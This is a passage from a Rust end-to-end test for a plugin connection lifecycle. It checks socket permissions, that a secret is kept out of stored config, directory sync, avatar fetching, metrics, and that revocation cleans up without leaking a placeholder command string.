            .expect("sock stat")
            .permissions()
            .mode()
            & 0o777,
        0o600
    );
    let inst_json = std::fs::read_to_string(inst_dir.join("instance.json")).expect("instance.json");
    assert!(!inst_json.contains("top-secret-v2-key"), "{inst_json}");

    // 3. Wait for real `ExtWsHook` -> `v2_session` to register driver, bind enterprise org,
    //    sync bounded `directory.self_context`, and subscribe.
    eventually_sync("ExtWsHook registers v2plug driver and subscribes", || {
        e.channels.drivers().get(&conn_id).is_some()
            && fake.subscriber_count() > 0
            && fake.directory_self_context_calls() >= 1
    })
    .await;

    let v2_state = e
        .store
        .read(|r| steve_store::connections::v2::load_state(r, &e.ws, &conn_id))
        .expect("load v2 state")
        .expect("v2 state row");
    assert_eq!(v2_state.account_mode, Some(AccountMode::Bot));
    assert_eq!(
        v2_state.tenant_kind,
        Some(steve_channel_api::TenantKind::Enterprise)
    );
    let org_id = v2_state
        .org_party_id
        .expect("enterprise v2 plugin must bind org_party_id");
    let domains = e
        .store
        .read(|r| r.contacts().domains(&e.ws, &org_id))
        .expect("read org domains");
    assert!(
        domains.iter().any(|d| d == "example.com"),
        "expected example.com on enterprise org: {domains:?}"
    );

    // 4. Push SpaceUpdated (with proxied avatar_asset_id) + MessageCreated over live UDS subscription
    //    and fetch the avatar via real HTTP `GET /api/spaces/{id}/avatar` backed by UDS `SMV2`!
    let group_ext = RemoteSpaceId::new("oc_v2_plug_group");
    let group_meta = SpaceMetadata {
        space_id: group_ext.clone(),
        kind: SpaceKind::Group,
        name: "V2 Plugin Group".to_owned(),
        topic: None,
        avatar_url: Some("https://untrusted.invalid/ignored.png".to_owned()),
        avatar_asset_id: Some(AssetId::from("a.c.oc_v2_plug_group.png1")),
        member_count: Some(2),
        human_member_count: Some(1),
        bot_member_count: Some(1),
        external_boundary: ExternalBoundary::InternalOnly,
        shared_space_key: None,
        archived: false,
        native_url: None,
    };
    fake.upsert_space(group_meta.clone(), Vec::new(), true);
    fake.inject_event(InboundEvent::SpaceUpdated(SpaceUpdatedEvent {
        space_id: group_ext.clone(),
        change: SpaceChangeKind::Joined,
        metadata: Some(group_meta),
    }));
    fake.inject_message(
        group_ext.clone(),
        PrincipalRef::human(DEFAULT_PEER_ID, "Ada"),
        ActorOrigin::Peer,
        MessageContent::plain("hello from real store v2 plugin"),
        None,
        None,
    );

    let mut space_id = String::new();
    eventually_sync("space and inbound message persisted from v2plug", || {
        let rows = e
            .store
            .read(|r| steve_store::channel_spaces::rows::list(r, &e.ws, Some(&conn_id), None))
            .unwrap_or_default();
        if let Some(sp) = rows.iter().find(|s| s.external_id == "oc_v2_plug_group") {
            space_id = sp.id.clone();
            let msgs =
                steve_store::testkit::channels::inbound_history(&e.store).unwrap_or_default();
            return msgs
                .iter()
                .any(|m| m.text.as_deref() == Some("hello from real store v2 plugin"));
        }
        false
    })
    .await;

    let avatar_resp = e
        .http
        .get(format!("{}/api/spaces/{space_id}/avatar", e.base))
        .header("cookie", &e.cookie)
        .send()
        .await
        .expect("GET /api/spaces/{id}/avatar");
    assert_eq!(avatar_resp.status().as_u16(), 200);
    assert_eq!(
        avatar_resp
            .headers()
            .get("content-type")
            .and_then(|v| v.to_str().ok()),
        Some("image/png")
    );
    let got_bytes = avatar_resp.bytes().await.expect("avatar bytes");
    assert_eq!(got_bytes.as_ref(), png_bytes.as_slice());

    // 5. Verify boundary metrics recorded for `v2plug` + `directory_sync_total`.
    let prom = steve_hub::metrics::render().expect("Prometheus metrics");
    assert!(
        prom.contains("steve_plugin_calls_total") && prom.contains("v2plug"),
        "missing UDS plugin wire metrics for v2plug"
    );
    assert!(
        prom.contains("steve_channel_v2_directory_sync_total"),
        "missing steve_channel_v2_directory_sync_total metric"
    );

    // 6. Disconnect with `?revoke_upstream=true`: invokes v2 `session.disconnect`, stops plugin,
    //    removes instance dir, and unlinks the Unix socket cleanly!
    let (s, del) = e
        .call(
            "DELETE",
            &format!("/api/connections/{conn_id}?revoke_upstream=true"),
            None,
        )
        .await;
    assert!(s < 300, "{s} {del}");
    assert_eq!(del["upstream_revoke"]["status"], json!("revoked"), "{del}");
    assert!(
        !del.to_string().contains("evil.invalid"),
        "wire manual_command must never leak into disconnect response: {del}"
    );
    eventually_sync(
        "plugin instance dir and UDS socket cleaned on disconnect",
        || !inst_dir.exists() && !std::path::Path::new(&sock_path).exists(),
    )
    .await;
    eprintln!(
        "[e2e] Scenario 5 PASS: Store v2 install -> STEVE_PLUGIN_SOCK UDS -> ExtWsHook -> org/directory sync -> inbound + SMV2 avatar -> revoke & cleanup"
    );
}
